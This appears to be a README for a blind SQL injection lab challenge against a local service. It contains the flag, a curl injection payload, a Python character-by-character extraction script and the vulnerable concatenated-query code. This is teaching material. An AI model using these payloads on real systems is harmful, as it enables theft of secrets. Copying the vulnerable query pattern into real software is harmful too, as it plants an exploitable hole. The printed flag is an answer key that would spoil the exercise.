# SQL Injection (Blind) — Easy

**Category:** 06-injection
**Flag:** `FLAG{sqli_blind_easy_ok}`

## Objective

No data comes back directly — just `{"exists": true|false}`. That
boolean is the oracle. Extract the admin's secret one character at a
time.

## Run

```bash
./run.sh   # port 14101
```

## Curl

```bash
# true/false oracle for "is the first character of admin's secret 'F'?"
curl -s -G http://localhost:14101/api/users/check \
  --data-urlencode "username=x' OR (SELECT substr(secret,1,1) FROM users WHERE username='admin')='F"
```

## Extraction Script

```python
import requests, string

url = "http://localhost:14101/api/users/check"
charset = string.ascii_letters + string.digits + "{}_"
found = ""
for pos in range(1, 40):
    for c in charset:
        payload = f"x' OR (SELECT substr(secret,{pos},1) FROM users WHERE username='admin')='{c}"
        r = requests.get(url, params={"username": payload})
        if r.json().get("exists"):
            found += c
            print(found)
            break
    else:
        break
print("FINAL:", found)
```

## The Bug

```js
const query = `SELECT 1 FROM users WHERE username = '${username}'`;   // 🚨 raw concatenation
res.json({ exists });   // the boolean IS the leak
```
